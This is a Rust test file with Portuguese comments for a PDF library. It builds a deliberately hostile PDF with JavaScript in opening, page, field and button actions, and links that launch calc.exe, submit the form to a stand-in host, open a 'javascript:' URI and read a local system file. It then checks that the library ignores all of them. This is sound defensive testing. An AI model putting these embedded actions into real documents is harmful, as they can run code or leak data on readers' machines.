//! JavaScript e ações do PDF ignorados (spec 37 R29): um arquivo com
//! JavaScript em todo lugar onde o formato permite (abertura, árvore de
//! nomes, página, campos e botão) e links com ações perigosas abre, desenha,
//! é preenchido e gravado sem que nada disso rode nem vire destino.

mod common;

use common::{build, obj, stream};
use papeo_pdf::edit::{self, FieldValue, Op};
use papeo_pdf::{Document, LinkTarget};

/// JavaScript que, se rodasse, mudaria os campos (o teste confere que não).
const JS: &str =
    "<< /S /JavaScript /JS (this.getField\\('total'\\).value = 999; event.value = 'x';) >>";

fn hostile_pdf() -> Vec<u8> {
    let link = |n: u32, y: u32, action: &str| {
        obj(
            n,
            &format!(
                "<< /Type /Annot /Subtype /Link /Rect [10 {y} 190 {}] /Border [0 0 0] /A {action} >>",
                y + 10
            ),
        )
    };
    build(
        &[
            obj(
                1,
                &format!(
                    "<< /Type /Catalog /Pages 2 0 R /AcroForm 10 0 R /OpenAction 5 0 R \
                     /AA << /WC {JS} /WS {JS} /DS {JS} >> \
                     /Names << /JavaScript << /Names [(inicio) 5 0 R] >> >> >>"
                ),
            ),
            obj(2, "<< /Type /Pages /Kids [3 0 R] /Count 1 >>"),
            obj(
                3,
                &format!(
                    "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 300] /Contents 4 0 R \
                     /AA << /O {JS} /C {JS} >> \
                     /Annots [20 0 R 21 0 R 22 0 R 30 0 R 31 0 R 32 0 R 33 0 R 34 0 R 35 0 R 36 0 R] >>"
                ),
            ),
            stream(4, "0.9 g 0 0 200 300 re f"),
            obj(5, JS),
            obj(
                10,
                "<< /Fields [20 0 R 21 0 R 22 0 R] /CO [21 0 R] /NeedAppearances true \
                 /DA (/Helv 0 Tf 0 g) /DR << /Font << /Helv 11 0 R >> >> >>",
            ),
            obj(
                11,
                "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>",
            ),
            obj(
                20,
                &format!(
                    "<< /Type /Annot /Subtype /Widget /P 3 0 R /FT /Tx /T (valor) \
                     /Rect [10 260 190 280] /DA (/Helv 10 Tf 0 g) /V (10) \
                     /AA << /K {JS} /F {JS} /V {JS} /C {JS} /Fo {JS} /Bl {JS} >> >>"
                ),
            ),
            obj(
                21,
                &format!(
                    "<< /Type /Annot /Subtype /Widget /P 3 0 R /FT /Tx /T (total) \
                     /Rect [10 230 190 250] /DA (/Helv 10 Tf 0 g) /V (0) \
                     /AA << /C {JS} /F {JS} >> >>"
                ),
            ),
            obj(
                22,
                &format!(
                    "<< /Type /Annot /Subtype /Widget /P 3 0 R /FT /Btn /Ff 65536 /T (enviar) \
                     /Rect [10 200 190 220] /A {JS} /AA << /D {JS} /U {JS} >> >>"
                ),
            ),
            link(30, 10, JS),
            link(31, 25, "<< /S /Launch /F (C:\\\\Windows\\\\System32\\\\calc.exe) >>"),
            link(
                32,
                40,
                "<< /S /SubmitForm /F << /FS /URL /F (https://coleta.example/form) >> >>",
            ),
            link(33, 55, "<< /S /URI /URI (javascript:app.alert\\(1\\)) >>"),
            link(34, 70, "<< /S /URI /URI (file:///C:/Windows/win.ini) >>"),
            link(35, 85, "<< /S /GoToR /F (outro.pdf) /D [0 /Fit] >>"),
            link(36, 100, "<< /S /URI /URI (https://papeo.example/ok) >>"),
        ],
        "",
    )
}

fn text_of(doc: &Document, name: &str) -> String {
    doc.fields(0)
        .unwrap()
        .into_iter()
        .find(|f| f.name == name)
        .unwrap_or_else(|| panic!("campo {name}"))
        .text
}

#[test]
fn javascript_and_actions_are_ignored() {
    let doc = Document::open(hostile_pdf()).expect("abre");
    // Desenha sem rodar a ação de abertura nem as da página.
    assert!(!doc.render_png(0, 1.0).unwrap().is_empty());

    // Dos sete links, só o `https` vira destino; JavaScript, Launch,
    // SubmitForm, GoToR, `javascript:` e `file:` ficam sem ação.
    let targets: Vec<LinkTarget> = doc
        .links(0)
        .unwrap()
        .into_iter()
        .map(|l| l.target)
        .collect();
    assert_eq!(
        targets,
        vec![LinkTarget::Uri("https://papeo.example/ok".into())]
    );

    // Os valores são os gravados: formatação e cálculo não rodaram.
    assert_eq!(text_of(&doc, "valor"), "10");
    assert_eq!(text_of(&doc, "total"), "0");

    // Preencher e gravar não dispara teclado, validação nem cálculo.
    let saved = edit::build(
        &doc,
        &[Op::SetField {
            name: "valor".into(),
            value: FieldValue::Text { text: "abc".into() },
        }],
    )
    .unwrap();
    let again = Document::open(saved).expect("reabre");
    assert_eq!(text_of(&again, "valor"), "abc");
    assert_eq!(text_of(&again, "total"), "0");
    assert!(!again.render_png(0, 1.0).unwrap().is_empty());
}
